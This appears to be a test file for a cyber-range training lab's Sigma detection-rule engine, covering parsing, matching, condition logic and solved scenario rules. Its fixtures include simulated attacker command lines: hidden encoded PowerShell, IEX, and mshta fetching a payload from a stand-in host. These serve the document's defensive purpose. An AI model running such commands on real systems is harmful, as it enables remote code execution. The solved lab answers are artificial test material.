// ============================================================
// CyberRange SOC — Sigma Lab engine tests (bun:test)
// Parser structure errors + matcher semantics + condition grammar
// + the three training scenarios' goal evaluation.
// Run: bun test tests/
// ============================================================
import { describe, expect, test } from 'bun:test'
// the pure engine lives inside the client component — re-implemented here
// by importing the component file is not possible under bun:test (JSX +
// lucide), so the engine primitives are extracted via the module's pure
// section. This test imports through a path that tree-shakes JSX? bun can
// import TSX directly.
import { parseSigmaYaml, evalCondition, matchSelection } from '../src/components/soc/sigma-lab'

describe('sigma yaml parser', () => {
  test('parses a canonical rule', () => {
    const y = `title: T\nstatus: experimental\nlogsource:\n  category: process_creation\n  product: windows\ndetection:\n  selection:\n    EventID: 1\n    Image|endswith: powershell.exe\n  condition: selection\n`
    const r = parseSigmaYaml(y)
    expect(r.ok).toBe(true)
    expect(r.rule?.title).toBe('T')
    expect(r.rule?.detection.condition).toBe('selection')
  })
  test('rejects missing condition/title and empty selections with readable errors', () => {
    const r = parseSigmaYaml('title: X\ndetection:\n  selection: {}\n')
    expect(r.ok).toBe(false)
    expect(r.errors.some((e) => e.includes('condition'))).toBe(true)
  })
})

describe('matcher semantics', () => {
  const sel = { EventID: ['1'], 'Image|endswith': ['powershell.exe'], 'CommandLine|contains': ['-enc'] }
  test('field AND + modifier contains', () => {
    expect(matchSelection(sel as never, { EventID: 1, Image: 'C:\\x\\powershell.exe', CommandLine: 'ps -enc abc' }).hit).toBe(true)
    expect(matchSelection(sel as never, { EventID: 1, Image: 'C:\\x\\powershell.exe', CommandLine: 'ps -File a.ps1' }).hit).toBe(false)
  })
  test('wildcard shorthand *val* and val* work without modifiers', () => {
    expect(matchSelection({ Image: ['*powershell*'] } as never, { Image: 'C:\\Windows\\powershell.exe' }).hit).toBe(true)
    expect(matchSelection({ Image: ['powershell*'] } as never, { Image: 'powershell.exe' }).hit).toBe(true)
  })
})

describe('condition grammar', () => {
  test('single / and / or / not', () => {
    expect(evalCondition('a', { a: true }).hit).toBe(true)
    expect(evalCondition('a and b', { a: true, b: false }).hit).toBe(false)
    expect(evalCondition('a or b', { a: true, b: false }).hit).toBe(true)
    expect(evalCondition('not a', { a: true }).hit).toBe(false)
  })
  test('N-of and all-of', () => {
    expect(evalCondition('1 of them', { a: false, b: true }).hit).toBe(true)
    expect(evalCondition('all of them', { a: true, b: false }).hit).toBe(false)
    expect(evalCondition('1 of sel_*', { sel_x: false, sel_y: true, other: true }).hit).toBe(true)
    expect(evalCondition('a and b', { a: true, c: true }).hit).toBe(false) // unknown selection => no hit
  })
})

// ---- scenario goal tests: the SOLVED rule for each lab scenario passes ----
import type { SigmaSelection } from '../src/components/soc/sigma-lab'

const LOLBIN_EVENTS = [
  { _id: 'E1', EventID: 1, Image: 'C:\\Windows\\System32\\WindowsPowerShell\\powershell.exe', ParentImage: 'C:\\Program Files\\Microsoft Office\\WINWORD.EXE', CommandLine: 'powershell.exe -nop -w hidden -enc SQBFAFgA' },
  { _id: 'E2', EventID: 1, Image: 'C:\\Windows\\System32\\WindowsPowerShell\\powershell.exe', ParentImage: 'C:\\Program Files\\Microsoft Office\\EXCEL.EXE', CommandLine: 'powershell.exe -w hidden -c IEX' },
  { _id: 'E3', EventID: 1, Image: 'C:\\Windows\\System32\\mshta.exe', ParentImage: 'C:\\Program Files\\Microsoft Office\\OUTLOOK.EXE', CommandLine: 'mshta.exe http://cdn-sync.example/payload.hta' },
  { _id: 'E4', EventID: 1, Image: 'C:\\Windows\\System32\\WindowsPowerShell\\powershell.exe', ParentImage: 'C:\\Windows\\CCM\\SCClient.exe', CommandLine: 'powershell.exe -ExecutionPolicy Bypass -File install.ps1' },
  { _id: 'E5', EventID: 1, Image: 'C:\\Windows\\System32\\WindowsPowerShell\\powershell.exe', ParentImage: 'C:\\Program Files\\RMM\\rmmSvc.exe', CommandLine: 'powershell.exe -Command Get-Service' },
  { _id: 'E6', EventID: 1, Image: 'C:\\Windows\\System32\\notepad.exe', ParentImage: 'C:\\Windows\\Explorer.EXE', CommandLine: 'notepad.exe notes.txt' },
]

function runRule(yaml: string, events: Array<Record<string, string | number>>): Set<string> {
  const p = parseSigmaYaml(yaml)
  if (!p.ok || !p.rule) throw new Error('parse failed: ' + p.errors.join('; '))
  const fired = new Set<string>()
  for (const ev of events) {
    const per: Record<string, boolean> = {}
    for (const [name, sel] of Object.entries(p.rule.detection.selections)) per[name] = matchSelection(sel as SigmaSelection, ev).hit
    if (evalCondition(p.rule.detection.condition, per).hit) fired.add(String(ev._id))
  }
  return fired
}

describe('lab scenarios — solved rules pass the goal', () => {
  test('lolbin: office-parented powershell OR mshta fires E1,E2,E3 only', () => {
    const solved = `title: Office-spawned script interpreter execution
detection:
  sel_ps:
    EventID: 1
    Image|endswith: powershell.exe
    ParentImage|contains: office
  sel_mshta:
    EventID: 1
    Image|endswith: mshta.exe
  condition: 1 of sel_*
`
    const fired = runRule(solved, LOLBIN_EVENTS)
    expect([...fired].sort()).toEqual(['E1', 'E2', 'E3'])
  })
  test('lolbin starter (no discriminator) over-fires — the teaching gap is real', () => {
    const starter = `title: T
detection:
  selection:
    EventID: 1
    Image|endswith: powershell.exe
  condition: selection
`
    const fired = runRule(starter, LOLBIN_EVENTS)
    expect(fired.has('E4')).toBe(true) // benign SCCM row fires with the starter
  })
  test('beacon: interval+connections+UA precondition fires F2,F4 only', () => {
    const solved = `title: Low-jitter beacon to rare destination
detection:
  selection:
    avg_interval_s|lt: 120
    avg_interval_s|gt: 0
    connections|gte: 40
    user_agent|contains: compatible
  condition: selection
`
    const events = [
      { _id: 'F1', avg_interval_s: 300, connections: 48, user_agent: 'backup-agent/2.4' },
      { _id: 'F2', avg_interval_s: 60, connections: 48, user_agent: 'Mozilla/5.0 (compatible)' },
      { _id: 'F3', avg_interval_s: 15, connections: 240, user_agent: 'ZoomClient/6.0' },
      { _id: 'F4', avg_interval_s: 90, connections: 40, user_agent: 'Mozilla/5.0 (compatible)' },
      { _id: 'F5', avg_interval_s: 0, connections: 12, user_agent: 'Mozilla/5.0 (Windows NT)' },
    ]
    expect([...runRule(solved, events)].sort()).toEqual(['F2', 'F4'])
  })
  test('spray: distinct-user floor fires S1 only', () => {
    const solved = `title: Password spray
detection:
  selection:
    result: failure
    distinct_users|gte: 20
  condition: selection
`
    const events = [
      { _id: 'S1', result: 'failure', distinct_users: 38 },
      { _id: 'S2', result: 'failure', distinct_users: 1 },
      { _id: 'S3', result: 'failure', distinct_users: 1 },
    ]
    expect([...runRule(solved, events)]).toEqual(['S1'])
  })
})

describe('block-list parsing (starter rules use it)', () => {
  test('falsepositives as a YAML block list parse cleanly', () => {
    const y = `title: T
description: d
logsource:
  category: process_creation
  product: windows
detection:
  selection:
    EventID: 1
    Image|endswith: powershell.exe
  condition: selection
falsepositives:
  - software deployment
level: high
`
    const r = parseSigmaYaml(y)
    expect(r.ok).toBe(true)
    expect(r.rule?.falsepositives).toEqual(['software deployment'])
  })
})
